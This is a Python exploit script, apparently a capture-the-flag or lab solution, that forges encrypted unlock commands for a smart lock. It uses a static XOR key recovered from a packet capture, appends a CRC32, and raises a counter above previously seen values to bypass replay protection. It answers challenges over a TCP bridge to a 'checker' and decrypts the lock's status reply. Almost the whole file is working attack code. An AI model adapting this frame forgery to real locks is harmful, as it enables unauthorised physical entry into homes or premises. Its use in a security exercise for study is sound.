#!/usr/bin/env python3
"""
Smart lock exploit — live TCP bridge client.

The checker ("the lock") connects to US on 9101/tcp, twice. Each time
it sends one NOTIFY line with a fresh challenge; we must answer with
one WRITE line containing a valid encrypted command frame, built with
a counter greater than any the lock has seen before.

Fill in the three marked values before running.
"""

import socket
import zlib

# --- recovered from the capture, confirmed consistent across 7 frames ---
KEY = bytes.fromhex("8433dc89c21679e9d9b532")  # 11-byte static XOR key

# --- YOU MUST SET THESE ---
UNLOCK_OPCODE = 0x01     # whichever of 0x01 / 0x02 you confirmed actually unlocks
COMMAND_HANDLE = "0x0025"  # the command-write value handle from your capture
START_COUNTER = 1000       # must be > the highest counter used in ANY frame in your pcap

HOST = "10.8.0.55"
PORT = 9101


def build_frame(opcode: int, counter: int, challenge: bytes) -> bytes:
    body = bytes([opcode]) + counter.to_bytes(2, "little") + challenge
    crc = zlib.crc32(body).to_bytes(4, "little")
    plaintext = body + crc
    return bytes(p ^ k for p, k in zip(plaintext, KEY))


def handle_connection(conn: socket.socket, counter: int) -> int:
    f = conn.makefile("rwb", buffering=0)

    line = f.readline().decode().strip()
    print("recv:", line)
    parts = line.split()
    if not parts or parts[0] != "NOTIFY":
        print("unexpected first line, aborting this connection")
        return counter

    challenge = bytes.fromhex(parts[2])

    frame = build_frame(UNLOCK_OPCODE, counter, challenge)
    out_line = f"WRITE {COMMAND_HANDLE} {frame.hex()}\n"
    print("send:", out_line.strip())
    f.write(out_line.encode())
    f.flush()

    reply = f.readline().decode().strip()
    print("recv:", reply)
    parts = reply.split()
    if parts and parts[0] == "NOTIFY":
        status_ct = bytes.fromhex(parts[2])
        status_pt = bytes(c ^ k for c, k in zip(status_ct, KEY))
        ok = "SUCCESS" if status_pt[0] == 0x00 else f"FAILED (status=0x{status_pt[0]:02x})"
        print(f"status: {ok}  (decrypted frame: {status_pt.hex()})")

    return counter + 1


def main():
    counter = START_COUNTER
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((HOST, PORT))
    srv.listen(5)
    print(f"listening on {HOST}:{PORT}")

    while True:
        conn, addr = srv.accept()
        print("connection from", addr)
        with conn:
            counter = handle_connection(conn, counter)


if __name__ == "__main__":
    main()
